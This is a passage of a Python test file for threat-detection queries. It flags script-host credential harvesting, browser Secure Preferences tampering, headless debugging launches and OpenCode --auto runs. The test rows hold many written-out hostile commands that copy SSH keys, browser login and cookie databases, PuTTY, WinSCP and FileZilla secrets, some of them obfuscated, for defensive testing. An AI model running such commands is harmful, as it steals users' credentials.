    (SYS32 + "cmd.exe", r"cmd /c type %APPDATA%\FileZilla\sitemanager.xml >> C:\ProgramData\zz9911probe\keys.txt", "wscript.exe", "explorer.exe", "FileZilla or SSH Key File Read + zz9911 IOC"),
    (SYS32 + "cmd.exe", r"cmd /c copy C:\Users\bob\.ssh\id_ed25519 C:\ProgramData\x\k", "wscript.exe", "", "FileZilla or SSH Key File Read"),
    (SYS32 + "cmd.exe", r'cmd /c copy /y "C:\Users\bob\AppData\Local\Google\Chrome\User Data\Default\Login Data" C:\ProgramData\x\ld', "wscript.exe", "", "Browser Credential DB Copied"),
    (SYS32 + "esentutl.exe", r'esentutl.exe /y "C:\Users\bob\AppData\Local\Microsoft\Edge\User Data\Default\Network\Cookies" /d C:\Temp\c /o', "cmd.exe", "wscript.exe", "Browser Credential DB Copied"),
    (SYS32 + r"WindowsPowerShell\v1.0\powershell.exe", r"powershell -w hidden -c Copy-Item $env:APPDATA\Mozilla\Firefox\Profiles\a1.default\key4.db C:\ProgramData\x", "svchost.exe", "services.exe", "Browser Credential DB Copied"),
    (SYS32 + "rundll32.exe", r'rundll32.exe "C:\ProgramData\zz9911probe\zzd64.dll", Run', "wscript.exe", "explorer.exe", "Script Host Ran Rundll32 DLL from ProgramData + zz9911 IOC"),
    # IOC suffix on top of behaviour: zz9911 script lineage, or the DEUTZ updater as grandparent
    (SYS32 + r"WindowsPowerShell\v1.0\powershell.exe", r"powershell -w hidden -nop -ep bypass -c cmdkey /list > C:\ProgramData\zz9911probe\sys.txt", "wscript.exe", "explorer.exe", "Windows Credential Manager Enumeration + zz9911 IOC"),
    (SYS32 + "reg.exe", r"reg query HKCU\Software\SimonTatham\PuTTY\Sessions", "wscript.exe", "DeutzUpdateTool.exe", "PuTTY or WinSCP Saved Sessions Read + zz9911 IOC"),    # forward-slash and ~ paths, key name followed by | ; )
    (CRED_PS, r'powershell -ep bypass -c "gc ~/.ssh/id_ed25519"', "wscript.exe", "", "FileZilla or SSH Key File Read"),
    (SYS32 + "cmd.exe", r"cmd /c type %USERPROFILE%\.ssh\id_rsa|clip", "wscript.exe", "", "FileZilla or SSH Key File Read"),
    (CRED_PS, r'powershell -c "$k=(gc $env:USERPROFILE\.ssh\id_rsa);$k"', "wscript.exe", "", "FileZilla or SSH Key File Read"),
    # browser stores: forward slashes, robocopy of the whole User Data dir, Local State read, inline .NET copy
    (CRED_PS, r'powershell -c "Copy-Item \"$env:LOCALAPPDATA/Google/Chrome/User Data/Default/Login Data\" C:/ProgramData/x"', "wscript.exe", "", "Browser Credential DB Copied"),
    (SYS32 + "robocopy.exe", r'robocopy "C:\Users\v\AppData\Local\Google\Chrome\User Data" C:\ProgramData\x "Login Data" /s', "cmd.exe", "wscript.exe", "Browser Credential DB Copied"),
    (CRED_PS, r'powershell -c "(gc \"$env:LOCALAPPDATA\Google\Chrome\User Data\Local State\" | ConvertFrom-Json).os_crypt.encrypted_key"', "wscript.exe", "", "Browser Credential DB Copied"),
    (CRED_PS, r"""powershell -c "[IO.File]::Copy('C:\Users\v\AppData\Local\Google\Chrome\User Data\Default\Login Data','C:\ProgramData\x\ld')""" + '"', "wscript.exe", "", "Browser Credential DB Copied"),
    # regedit export and PowerShell registry aliases
    (SYS32 + "cmd.exe", r'cmd /c regedit /e C:\ProgramData\x\p.reg "HKEY_CURRENT_USER\Software\SimonTatham\PuTTY"', "wscript.exe", "", "PuTTY or WinSCP Saved Sessions Read"),
    (WIN + r"\Windows\regedit.exe", r"regedit.exe /ea p.reg HKEY_CURRENT_USER\Software\SimonTatham\PuTTY", "wscript.exe", "", "PuTTY or WinSCP Saved Sessions Read"),
    (CRED_PS, r'powershell -c "dir HKCU:\Software\SimonTatham\PuTTY\Sessions"', "wscript.exe", "", "PuTTY or WinSCP Saved Sessions Read"),
    (CRED_PS, r"""powershell -c "gpv 'HKCU:\Software\Martin Prikryl\WinSCP 2\Sessions\srv' Password""" + '"', "wscript.exe", "", "PuTTY or WinSCP Saved Sessions Read"),
    # WMI Win32_Process.Create, a task running cmd directly, conhost --headless hop
    (SYS32 + "cmd.exe", r"cmd /c cmdkey /list > C:\ProgramData\x\keys.txt", "WmiPrvSE.exe", "svchost.exe", "Windows Credential Manager Enumeration"),
    (SYS32 + "cmdkey.exe", "cmdkey.exe /list", "cmd.exe", "WmiPrvSE.exe", "Windows Credential Manager Enumeration"),
    (SYS32 + "cmd.exe", r"cmd /c type %APPDATA%\FileZilla\sitemanager.xml >> C:\ProgramData\x\k.txt", "svchost.exe", "services.exe", "FileZilla or SSH Key File Read"),
    (CRED_PS, 'powershell -c "cmdkey /list"', "conhost.exe", "wscript.exe", "Windows Credential Manager Enumeration"),
    # findstr - flags, Select-String on FileZilla, en dash parameter prefix
    (SYS32 + "findstr.exe", r'findstr -s -m -i "Login Data" C:\Users\*', "cmd.exe", "wscript.exe", "Browser Credential Store Search"),
    (CRED_PS, r'powershell -c "sls -Path $env:APPDATA\FileZilla\sitemanager.xml -Pattern Pass"', "wscript.exe", "", "FileZilla or SSH Key File Read"),
    (CRED_PS, 'powershell \u2013w hidden -c "Copy-Item \\"C:\\Users\\v\\AppData\\Local\\Google\\Chrome\\User Data\\Default\\Login Data\\" C:\\ProgramData\\x"', "explorer.exe", "", "Browser Credential DB Copied"),
    # 8.3 short path and a DLL with another extension
    (SYS32 + "rundll32.exe", r"rundll32.exe C:\PROGRA~3\zz9911probe\zzd64.dll,Run", "wscript.exe", "", "Script Host Ran Rundll32 DLL from ProgramData + zz9911 IOC"),
    (SYS32 + "rundll32.exe", r'rundll32.exe "C:\ProgramData\zz9911probe\zzd64.dat",Run', "wscript.exe", "", "Script Host Ran Rundll32 DLL from ProgramData + zz9911 IOC"),
    # bulk folder grabs: whole .ssh, FileZilla and browser profile directories
    (SYS32 + "xcopy.exe", r'xcopy /e /i /y "C:\Users\bob\.ssh" C:\ProgramData\zz9911probe\ssh', "cmd.exe", "wscript.exe", "FileZilla or SSH Key File Read + zz9911 IOC"),
    (SYS32 + "robocopy.exe", r"robocopy C:\Users\bob\.ssh C:\ProgramData\zz\s /e", "powershell.exe", "wscript.exe", "FileZilla or SSH Key File Read"),
    (CRED_PS, r'powershell -c "Copy-Item $env:USERPROFILE\.ssh\* C:\ProgramData\zz\"', "wscript.exe", "", "FileZilla or SSH Key File Read"),
    (SYS32 + "xcopy.exe", r'xcopy "C:\Users\a\AppData\Roaming\FileZilla" C:\ProgramData\zz\fz /e /i', "wscript.exe", "", "FileZilla or SSH Key File Read"),
    (CRED_PS, r'powershell -c "Copy-Item -Recurse \"$env:LOCALAPPDATA\Google\Chrome\User Data\Default\" C:\ProgramData\zz\p"', "wscript.exe", "", "Browser Credential DB Copied"),
    (SYS32 + "robocopy.exe", r'robocopy "C:\Users\v\AppData\Local\Microsoft\Edge\User Data" D:\loot /e', "cmd.exe", "wscript.exe", "Browser Credential DB Copied"),
    # vendor parent key queried or exported recursively
    (SYS32 + "reg.exe", r"reg query HKCU\Software\SimonTatham /s", "wscript.exe", "", "PuTTY or WinSCP Saved Sessions Read"),
    (SYS32 + "reg.exe", r'reg query "HKCU\Software\Martin Prikryl" /s', "wscript.exe", "", "PuTTY or WinSCP Saved Sessions Read"),
    (SYS32 + "reg.exe", r"reg export HKCU\Software\SimonTatham out.reg", "wscript.exe", "", "PuTTY or WinSCP Saved Sessions Read"),
    # wildcards instead of full file names
    (SYS32 + "cmd.exe", r'cmd /c copy "C:\Users\bob\AppData\Local\Google\Chrome\User Data\Default\Login*" C:\ProgramData\x', "wscript.exe", "", "Browser Credential DB Copied"),
    (SYS32 + "cmd.exe", r'cmd /c copy "%APPDATA%\FileZilla\*.xml" C:\ProgramData\x', "wscript.exe", "", "FileZilla or SSH Key File Read"),
    (SYS32 + "cmd.exe", r"cmd /c copy C:\Users\bob\.ssh\id_* C:\ProgramData\x", "wscript.exe", "", "FileZilla or SSH Key File Read"),
    (CRED_PS, r"powershell -w hidden -c Copy-Item $env:USERPROFILE\.ssh\id_* $env:TEMP", "explorer.exe", "", "FileZilla or SSH Key File Read"),
    # zipped before upload
    (CRED_PS, r"powershell -w hidden -c Compress-Archive -Path $env:USERPROFILE\.ssh -DestinationPath C:\ProgramData\x\s.zip", "explorer.exe", "", "FileZilla or SSH Key File Read"),
    (CRED_PS, r'powershell -w hidden -c Compress-Archive -Path "C:\Users\bob\AppData\Local\Google\Chrome\User Data\Default\Login Data" -DestinationPath C:\ProgramData\x\c.zip', "explorer.exe", "", "Browser Credential DB Copied"),
    # caret-obfuscated cmd builtins (no child process to catch)
    (SYS32 + "cmd.exe", r'cmd /c co^py "C:\Users\bob\AppData\Local\Google\Chrome\User Data\Default\Login Data" C:\ProgramData\x\ld', "wscript.exe", "", "Browser Credential DB Copied"),
    (SYS32 + "cmd.exe", r"cmd /c ty^pe C:\Users\bob\.ssh\id_rsa", "wscript.exe", "", "FileZilla or SSH Key File Read"),
    (SYS32 + "cmd.exe", r"cmd /c type C:\u\.s^sh\id_rsa", "wscript.exe", "", "FileZilla or SSH Key File Read"),  # caret inside the path
    (SYS32 + "cmd.exe", r"cmd /c type C:\Users\k\AppData\Roaming\FileZilla\*.xml", "wscript.exe", "", "FileZilla or SSH Key File Read"),
    (CRED_PS, r'powershell -c "gc $env:APPDATA\FileZilla\*.xml"', "wscript.exe", "", "FileZilla or SSH Key File Read"),
    (SYS32 + "cmd.exe", r"cmd /c type C:\Users\k\AppData\Roaming\FileZilla\*.xml>>C:\ProgramData\x\k.txt", "wscript.exe", "", "FileZilla or SSH Key File Read"),  # no space before > | ;
    (SYS32 + "cmd.exe", r'cmd /c type "%APPDATA%\FileZilla\*.xml"|clip', "wscript.exe", "", "FileZilla or SSH Key File Read"),
    (CRED_PS, r'powershell -c "$x=(gc $env:APPDATA\FileZilla\*.xml);$x"', "wscript.exe", "", "FileZilla or SSH Key File Read"),
    (SYS32 + "cmd.exe", r"cmd /c copy %APPDATA%\FileZilla\*.* C:\ProgramData\x", "wscript.exe", "", "FileZilla or SSH Key File Read"),
    (SYS32 + "cmd.exe", r'cmd /c copy "C:\Users\kim\.ssh\" D:\bk', "wscript.exe", "", "FileZilla or SSH Key File Read"),  # slash, then the closing quote
]
CRED_BENIGN = [
    # admins typing at an interactive console
    (SYS32 + "cmdkey.exe", "cmdkey /list", "cmd.exe", "explorer.exe"),
    (SYS32 + "cmdkey.exe", "cmdkey /list", "powershell.exe", "explorer.exe"),
    (SYS32 + "reg.exe", r"reg query HKCU\Software\SimonTatham\PuTTY\Sessions", "cmd.exe", "explorer.exe"),
    # -w* switches that are not a hidden window (console PowerShell under explorer)
    (CRED_PS, r'powershell.exe -NoProfile -Command "cmdkey /list | Out-File C:\Temp\cred-audit.txt -Width 1000"', "cmd.exe", "explorer.exe"),
    (CRED_PS, r'powershell -c "Get-ChildItem HKCU:\Software\SimonTatham\PuTTY\Sessions | Out-String -Width 160"', "cmd.exe", "explorer.exe"),
    (SYS32 + "pwsh.exe", r'pwsh.exe -wd H:\ -Command "cmdkey /list:git:https://git.example.com"', "explorer.exe", ""),
    (CRED_PS, r"powershell -File Map-Drives.ps1 -WaitSeconds 10 -Note cmdkey /list", "explorer.exe", ""),
    (CRED_PS, r'powershell -c "ping -n 1 -w 1000 fs01 | Out-Null; cmdkey /list"', "explorer.exe", ""),
    (SYS32 + "cmd.exe", r'cmd /c regedit /s "C:\IT\SimonTatham-PuTTY.reg"', "wscript.exe", ""),
    # the apps themselves and browsers
    (WIN + r"\Program Files\PuTTY\putty.exe", "putty.exe -load prod", "explorer.exe", ""),
    (WIN + r"\Program Files (x86)\WinSCP\WinSCP.exe", "WinSCP.exe", "explorer.exe", ""),
    (WIN + r"\Program Files\Google\Chrome\Application\chrome.exe", "chrome.exe --type=utility", "chrome.exe", "explorer.exe"),
    # script-launched but not credential collection
    (SYS32 + "findstr.exe", r"findstr /i timeout C:\logs\Cookies\sync.log", "cmd.exe", "wscript.exe"),
    (SYS32 + "cmd.exe", r'cmd /c chrome.exe --user-data-dir="C:\Users\qa\AppData\Local\Google\Chrome\User Data"', "powershell.exe", "wscript.exe"),
    (SYS32 + "cmd.exe", r"cmd /c type C:\Users\bob\.ssh\id_rsa.pub", "wscript.exe", ""),
    (SYS32 + "cmd.exe", r"cmd /c ssh -i C:\Users\svc\.ssh\id_rsa deploy@web01 uptime", "cmd.exe", "svchost.exe"),
    (SYS32 + "reg.exe", r"reg add HKCU\Software\SimonTatham\PuTTY\Sessions\prod /v HostName /d web01 /f", "wscript.exe", ""),
    (SYS32 + "rundll32.exe", r"rundll32.exe C:\Windows\System32\shell32.dll,Control_RunDLL", "wscript.exe", ""),
    (SYS32 + "cmd.exe", r'cmd /c copy "C:\Program Files\FileZilla FTP Client\filezilla.exe" C:\ProgramData\x', "wscript.exe", ""),
    (SYS32 + "cmd.exe", r"cmd /c type C:\Users\bob\.ssh\config", "wscript.exe", ""),
    (SYS32 + "cmd.exe", r'cmd /c type "C:\Users\bob\.ssh\known_hosts"', "wscript.exe", ""),
    (SYS32 + "cmd.exe", r'cmd /c mkdir "C:\Users\kim\.ssh\"', "wscript.exe", ""),
    (SYS32 + "cmd.exe", r"cmd /c type C:\u\.s^sh\id_rsa.pub", "wscript.exe", ""),
    (SYS32 + "cmd.exe", r"cmd /c type C:\logs\FileZilla\*.xml", "wscript.exe", ""),  # not the user profile folder
    (SYS32 + "cmd.exe", r"cmd /c type C:\logs\FileZilla\*.xml>C:\logs\all.txt", "wscript.exe", ""),
    (SYS32 + "cmd.exe", r"cmd /c type C:\it\note.txt & del %APPDATA%\FileZilla\*.xml>nul", "wscript.exe", ""),
    (CRED_PS, r'powershell.exe -c "New-Item -Type Directory $env:APPDATA\FileZilla"', "svchost.exe", ""),
    # New-Item -Type (alias of -ItemType) creating the .ssh folder from a task or hidden PowerShell
    (CRED_PS, r'powershell.exe -NoProfile -WindowStyle Hidden -Command "New-Item -Type Directory -Force -Path $env:USERPROFILE\.ssh"', "svchost.exe", ""),
    (CRED_PS, r'powershell.exe -c "ni -Type Directory C:\Users\build\.ssh -ErrorAction SilentlyContinue"', "svchost.exe", ""),
    # tunable agent allowlist
    (SYS32 + "cmdkey.exe", "cmdkey /list", "powershell.exe", "backup_agent_example.exe"),
    # IOC alone never surfaces
    (SYS32 + "wscript.exe", r'wscript.exe "C:\ProgramData\Microsoft\Windows\Start Menu\Programs\Startup\zz9911v10.vbs"', "DeutzUpdateTool.exe", ""),
    (SYS32 + r"WindowsPowerShell\v1.0\powershell.exe", "powershell -w hidden -c iwr https://deutz-diagnose.de/zz9911b/p.ps1", "wscript.exe", ""),
]


def _cred(image, cmd, parent, gparent, host="ws01"):
    out = cql_pipeline(CRED_HARVEST, {"event_platform": "Win", "ImageFileName": image, "CommandLine": cmd,
                                      "ParentBaseFileName": parent, "GrandParentBaseFileName": gparent, "ComputerName": host})
    return out and out.get("Signal")


def test_script_host_cred_harvest_cql_attacks():
    for image, cmd, parent, gparent, want in CRED_CASES:
        got = _cred(image, cmd, parent, gparent)
        assert got == want, (cmd, got, want)


def test_script_host_cred_harvest_cql_benign():
    for row in CRED_BENIGN:
        got = _cred(*row)
        assert got is None, (row[1], got)


def test_script_host_cred_harvest_cql_sort_keeps_rare_rows():
    assert _read(CRED_HARVEST).rstrip().endswith("| sort(ExecCount, order=desc, limit=20000)")



# ---------- T1176.001 ClickFix "PDF Viewer" Secure Preferences tamper / headless CDP / OpenCode --auto (KQL) ----------
SECPREF_KQL = "kql/persistence/browser-secure-preferences-tamper.kql"


def _secpref_parts():
    kql = _read(SECPREF_KQL)
    assert kql, "Secure Preferences tamper KQL hunt missing"
    rx = dict(re.findall(r'let (\w+Rx) = @"(.*)";', kql))
    lists = {n: _kql_list(kql, n) for n in ("BrowserProcs", "BrowserHelpers", "ScriptHosts", "AutomationParents", "TaskParents")}
    labels = re.findall(r'"([^"]+)"\)?,?\s*$', re.search(r"Signal = case\((.*?)\"\"\)", kql, re.S).group(1), re.M)
    assert len(labels) == 3, labels
    sev = re.search(r'Severity = iff\(IocHit, "(\w+)", "(\w+)"\)', kql).groups()
    _pin(kql,  # the branch rules in secpref_file / secpref_proc are copied by hand
        "where not(InitiatingProcessFileName in~ (BrowserProcs) or InitiatingProcessFileName in~ (BrowserHelpers))",
        'where FolderPath matches regex UserDataRx or (FileName =~ "Secure Preferences" and InitiatingProcessFileName in~ (ScriptHosts))',
        'OpenCodeAuto = (FileName =~ "opencode.exe" or (FileName =~ "node.exe" and ProcessCommandLine matches regex OpencodeRx))\n    and ProcessCommandLine matches regex AutoRx',
        'OcPath = iff(FileName =~ "opencode.exe", FolderPath, extract(@"',
        "FileName in~ (BrowserProcs) and ProcessCommandLine matches regex DebugOrExtRx\n        and (ProcessCommandLine matches regex HeadlessRx or InitiatingProcessFileName in~ (ScriptHosts))\n"
        "        and not(InitiatingProcessFileName in~ (BrowserProcs) or InitiatingProcessFileName in~ (AutomationParents)),",
        "OpenCodeAuto and InitiatingProcessFileName in~ (ScriptHosts) and InitiatingProcessParentFileName in~ (TaskParents),",
        "OpenCodeAuto and OcPath matches regex LocalAppDataRx and not(OcPath matches regex OpencodeInstallRx),",
        'IocHit = strcat(Path, " ", CommandLine, " ", ParentCommandLine) matches regex IocRx')
    return kql, rx, lists, labels, sev


def _secpref_ioc(rx, sev, *texts):
    return sev[0] if re.search(rx["IocRx"], " ".join(texts)) else sev[1]


def secpref_file(name, folder, proc, cmd="", action="FileModified"):
    """Emulate the DeviceFileEvents branch: Preferences/Secure Preferences written by a non-browser process."""
    kql, rx, L, _, sev = _secpref_parts()
    label = re.search(r'Signal = "([^"]+)"', kql).group(1)
    p = proc.lower()
    if action not in re.findall(r'"(File\w+)"', kql) or name.lower() not in ("secure preferences", "preferences"):
        return None
    if p in L["BrowserProcs"] or p in L["BrowserHelpers"]:
        return None
    if not (re.search(rx["UserDataRx"], folder) or (name.lower() == "secure preferences" and p in L["ScriptHosts"])):
        return None
    return label, _secpref_ioc(rx, sev, folder, cmd)  # file branch has no ParentCommandLine


def secpref_proc(proc, folder, cmd, parent, parent_cmd="", gparent="explorer.exe"):
    """Emulate the DeviceProcessEvents branch: headless CDP/extension launch and OpenCode --auto, first match wins."""
    kql, rx, L, labels, sev = _secpref_parts()
    p, pp, gp = proc.lower(), parent.lower(), gparent.lower()
    oc = re.search(re.search(r'extract\(@"(.*?)", 1, ProcessCommandLine\)', kql).group(1), cmd)  # OcPath: only where the OpenCode binary or script lives
    where = folder if p == "opencode.exe" else (oc.group(1) if oc else "")
    is_oc = (p == "opencode.exe" or (p == "node.exe" and re.search(rx["OpencodeRx"], cmd))) and re.search(rx["AutoRx"], cmd)
    conds = [
        p in L["BrowserProcs"] and re.search(rx["DebugOrExtRx"], cmd)
            and (re.search(rx["HeadlessRx"], cmd) or pp in L["ScriptHosts"])
            and pp not in L["BrowserProcs"] and pp not in L["AutomationParents"],
        is_oc and pp in L["ScriptHosts"] and gp in L["TaskParents"],
        is_oc and re.search(rx["LocalAppDataRx"], where) and not re.search(rx["OpencodeInstallRx"], where),
    ]
    label = next((lbl for c, lbl in zip(conds, labels) if c), None)
    return label and (label, _secpref_ioc(rx, sev, folder, cmd, parent_cmd))


SP_U = r"C:\Users\bob\AppData\Local"
SECPREF_FILE_CASES = [  # (FileName, FolderPath, InitiatingProcessFileName, InitiatingProcessCommandLine, want label substring, severity)
    ("Secure Preferences", SP_U + r"\Google\Chrome\User Data\Default\Secure Preferences", "powershell.exe",
     r"powershell.exe -nop -w hidden -c . $env:TEMP\i.ps1", "Non-Browser", "high"),
    ("Secure Preferences", SP_U + r"\Google\Chrome\User Data\Default\Secure Preferences", "powershell.exe",
     r"powershell.exe -WindowStyle Hidden -ExecutionPolicy Bypass -File C:\Users\bob\AppData\Local\PDFViewer\maintenance\maintenance.ps1", "Non-Browser", "critical"),
    ("Preferences", SP_U + r"\Microsoft\Edge\User Data\Profile 1\Preferences", "pwsh.exe", "pwsh -c .\\x.ps1", "Non-Browser", "high"),
    ("Secure Preferences", SP_U + r"\BraveSoftware\Brave-Browser\User Data\Default\Secure Preferences", "python.exe", "python p.py", "Non-Browser", "high"),
    ("Secure Preferences", r"C:\Users\bob\AppData\Roaming\Opera Software\Opera Stable\Secure Preferences", "powershell.exe", "powershell -c x", "Non-Browser", "high"),
    ("Secure Preferences", SP_U + r"\Vivaldi\User Data\Default\Secure Preferences", "svcupd.exe", "svcupd.exe", "Non-Browser", "high"),
    ("Secure Preferences", SP_U + r"\BraveSoftware\Brave-Browser-Beta\User Data\Default\Secure Preferences", "node.exe", "node i.js", "Non-Browser", "high"),
    ("Secure Preferences", SP_U + r"\BraveSoftware\Brave-Browser-Nightly\User Data\Default\Secure Preferences", "node.exe", "node i.js", "Non-Browser", "high"),
    # written through the temporary directory junction: path is not a browser dir, but a script host wrote Secure Preferences
    ("Secure Preferences", SP_U + r"\Temp\ud_4f2a\Default\Secure Preferences", "powershell.exe", "powershell -c x", "Non-Browser", "high"),
    # benign: the browser and its own helpers, other Chromium apps, generic Preferences files
    ("Secure Preferences", SP_U + r"\Google\Chrome\User Data\Default\Secure Preferences", "chrome.exe", "chrome.exe", None, None),
    ("Preferences", SP_U + r"\Microsoft\Edge\User Data\Default\Preferences", "msedge.exe", "msedge.exe", None, None),
    ("Secure Preferences", SP_U + r"\Google\Chrome\User Data\Default\Secure Preferences", "elevation_service.exe", "", None, None),
    ("Secure Preferences", SP_U + r"\Google\Chrome\User Data\Default\Secure Preferences", "updater.exe", "", None, None),
    ("Secure Preferences", r"C:\Users\bob\AppData\Roaming\Slack\Secure Preferences", "slack.exe", "slack.exe", None, None),
    ("Preferences", r"C:\src\app\Preferences", "powershell.exe", "powershell -c x", None, None),
]

CHROME = r"C:\Program Files\Google\Chrome\Application\chrome.exe"
SECPREF_PROC_CASES = [  # (FileName, FolderPath, ProcessCommandLine, parent, parent cmd, grandparent, want, severity)
    ("chrome.exe", CHROME, '"%s" --headless=new --remote-debugging-port=9222 --user-data-dir="%s\\Temp\\ud_4f2a"' % (CHROME, SP_U),
     "powershell.exe", r"powershell -nop -c . C:\Users\bob\AppData\Local\Temp\i.ps1", "explorer.exe", "Headless", "high"),
    ("msedge.exe", r"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe",
     r"msedge.exe --headless --load-extension=C:\Users\bob\AppData\Local\PDFViewerExt", "cmd.exe", "cmd /c x", "explorer.exe", "Headless", "critical"),
    ("brave.exe", "brave.exe", "brave.exe --remote-debugging-port=9333 --headless", "wscript.exe", "", "explorer.exe", "Headless", "high"),
    ("opencode.exe", SP_U + r"\PDFViewer\opencode\opencode.exe", r"opencode.exe run --auto -f C:\Users\bob\AppData\Local\PDFViewer\ai\prompt.md",
     "powershell.exe", r"powershell -File C:\Users\bob\AppData\Local\PDFViewer\run-ai.ps1", "powershell.exe", "LocalAppData", "critical"),
    ("opencode.exe", SP_U + r"\SysHelper\oc\opencode.exe", "opencode.exe run --auto task", "powershell.exe", "", "explorer.exe", "LocalAppData", "high"),
    ("node.exe", r"C:\Program Files\nodejs\node.exe", r"node.exe C:\Users\bob\AppData\Local\x\opencode\bin\opencode.js run --auto", "cmd.exe", "", "explorer.exe", "LocalAppData", "high"),
    # quoted script path with a space in a folder name
    ("node.exe", r"C:\Program Files\nodejs\node.exe", r'"C:\Program Files\nodejs\node.exe" "C:\Users\raj\AppData\Local\My Tool\opencode\cli.js" --auto',
     "cmd.exe", "", "explorer.exe", "LocalAppData", "high"),
    ("opencode.exe", SP_U + r"\Microsoft\WinGet\Packages\SST.opencode\opencode.exe", "opencode.exe run --auto p",
     "powershell.exe", "powershell -WindowStyle Hidden -ExecutionPolicy Bypass -File t.ps1", "svchost.exe", "Scheduled", "high"),
    # single-dash and slash switches, quoted arguments, CDP over a pipe
    ("chrome.exe", CHROME, r"chrome.exe -headless -remote-debugging-port=9222 --user-data-dir=C:\t\j", "powershell.exe", "", "explorer.exe", "Headless", "high"),
    ("chrome.exe", CHROME, "chrome.exe /headless /remote-debugging-port=9222", "powershell.exe", "", "explorer.exe", "Headless", "high"),
    ("chrome.exe", CHROME, '"chrome.exe" "--headless=new" "--remote-debugging-port=9222"', "powershell.exe", "", "explorer.exe", "Headless", "high"),
    ("chrome.exe", CHROME, r"chrome.exe --headless=new --remote-debugging-pipe --enable-unsafe-extension-debugging --user-data-dir=C:\t\j", "python.exe", "", "explorer.exe", "Headless", "high"),
    ("opencode.exe", SP_U + r"\PDFViewer\opencode\opencode.exe", 'opencode.exe run "--auto"', "powershell.exe", "", "explorer.exe", "LocalAppData", "critical"),
    # quoted switch value (Chromium strips the quotes), and a hidden/off-screen non-headless browser from a script host
    ("chrome.exe", CHROME, '"%s" --headless="new" --remote-debugging-port=9222' % CHROME, "powershell.exe", "", "explorer.exe", "Headless", "high"),
    ("chrome.exe", CHROME, '"%s" --window-position=-32000,-32000 --remote-debugging-port=9222 --user-data-dir=C:\\t\\j' % CHROME,
     "powershell.exe", "", "explorer.exe", "Headless", "high"),
    # benign: browser automation from test runners, plain headless, browser children, dev debugging, interactive opencode
    ("chrome.exe", CHROME, "chrome.exe --headless --remote-debugging-port=0 --disable-gpu", "chromedriver.exe", "", "java.exe", None, None),
    ("chrome.exe", CHROME, "chrome.exe --headless=new --remote-debugging-port=9222", "node.exe", "node puppeteer.js", "Code.exe", None, None),
    ("chrome.exe", CHROME, "chrome.exe --headless --dump-dom https://example.com", "powershell.exe", "", "explorer.exe", None, None),
    ("chrome.exe", CHROME, "chrome.exe --type=renderer --headless --remote-debugging-port=9222", "chrome.exe", "", "powershell.exe", None, None),
    ("chrome.exe", CHROME, "chrome.exe --remote-debugging-port=9222", "explorer.exe", "", "userinit.exe", None, None),
    ("opencode.exe", SP_U + r"\Microsoft\WinGet\Packages\SST.opencode\opencode.exe", "opencode.exe run --auto fix tests",
     "pwsh.exe", "pwsh", "WindowsTerminal.exe", None, None),
    ("opencode.exe", SP_U + r"\SysHelper\oc\opencode.exe", "opencode.exe", "pwsh.exe", "pwsh", "WindowsTerminal.exe", None, None),
    ("opencode.exe", SP_U + r"\SysHelper\oc\opencode.exe", "opencode.exe --autoupdate", "pwsh.exe", "pwsh", "WindowsTerminal.exe", None, None),
    ("node.exe", r"C:\Program Files\nodejs\node.exe", r"node.exe C:\Users\bob\AppData\Roaming\npm\node_modules\opencode-ai\bin\opencode run --auto",
     "pwsh.exe", "pwsh", "WindowsTerminal.exe", None, None),
    # npm-global opencode under per-user node version managers (Volta, fnm) and pnpm's default global dir
    ("node.exe", r"C:\Users\dev\AppData\Local\Volta\tools\image\node\20.11.0\node.exe",
     r'C:\Users\dev\AppData\Local\Volta\tools\image\node\20.11.0\node.exe C:\Users\dev\AppData\Roaming\npm\node_modules\opencode-ai\bin\opencode run --auto "fix tests"',
     "pwsh.exe", "pwsh", "WindowsTerminal.exe", None, None),
    ("node.exe", r"C:\Users\dev\AppData\Local\fnm_multishells\12345_1700000000000\node.exe",
     r"node C:\Users\dev\AppData\Roaming\fnm\node-versions\v20\installation\node_modules\opencode-ai\bin\opencode --auto", "pwsh.exe", "pwsh", "WindowsTerminal.exe", None, None),
    ("opencode.exe", r"C:\Users\dev\AppData\Local\pnpm\global\5\.pnpm\opencode-windows-x64@1.0.0\node_modules\opencode-windows-x64\bin\opencode.exe",
     "opencode.exe run --auto", "node.exe", "node", "pwsh.exe", None, None),
    # spaces in the user name: allowlisted cache; script elsewhere while node itself and another argument are under LocalAppData
    ("node.exe", r"C:\Program Files\nodejs\node.exe",
     r'"C:\Program Files\nodejs\node.exe" "C:\Users\raj k\AppData\Local\npm-cache\_npx\a1\node_modules\opencode-ai\bin\opencode" --auto', "cmd.exe", "cmd", "pwsh.exe", None, None),
    ("node.exe", r"C:\Users\raj k\AppData\Local\Tools\node.exe",
     r'"C:\Users\raj k\AppData\Local\Tools\node.exe" "C:\Users\raj k\src\opencode\cli.js" --auto -f "C:\Users\raj k\AppData\Local\notes.md"', "cmd.exe", "cmd", "pwsh.exe", None, None),
    # Cypress (Electron) and Bun/Deno launch browsers directly, like node
    ("chrome.exe", CHROME, '"%s" --headless=new --remote-debugging-port=53120 --load-extension=C:\\Users\\ci\\AppData\\Local\\Temp\\cypress\\extension' % CHROME,
     "Cypress.exe", "", "node.exe", None, None),
    ("chrome.exe", CHROME, "chrome.exe --headless=new --remote-debugging-port=0", "bun.exe", "bun test", "pwsh.exe", None, None),
    ("chrome.exe", CHROME, "chrome.exe --headless-shell --remote-debugging-portal=1", "powershell.exe", "", "explorer.exe", None, None),
    # npm -g under fnm (multishell prefix) and Yarn classic global installs
    ("node.exe", r"C:\Users\dev\AppData\Local\fnm_multishells\21408_1766300000000\node.exe",
     r'"C:\Users\dev\AppData\Local\fnm_multishells\21408_1766300000000\node.exe" "C:\Users\dev\AppData\Local\fnm_multishells\21408_1766300000000\node_modules\opencode-ai\bin\opencode" --auto',
     "cmd.exe", "cmd", "pwsh.exe", None, None),
    ("node.exe", r"C:\Program Files\nodejs\node.exe", r'node.exe "C:\Users\dev\AppData\Local\Yarn\bin\..\Data\global\node_modules\opencode-ai\bin\opencode" --auto',
     "cmd.exe", "cmd", "pwsh.exe", None, None),
    ("opencode.exe", r"C:\Users\dev\AppData\Local\Yarn\Data\global\node_modules\opencode-windows-x64\bin\opencode.exe", "opencode.exe --auto",
     "node.exe", "node", "cmd.exe", None, None),
    # npx and pnpm dlx default caches
    ("node.exe", r"C:\Program Files\nodejs\node.exe",
     r'"C:\Program Files\nodejs\node.exe" "C:\Users\bob\AppData\Local\npm-cache\_npx\a1b2c3\node_modules\opencode-ai\bin\opencode" run --auto "fix tests"',
     "cmd.exe", "npx opencode-ai run --auto", "pwsh.exe", None, None),
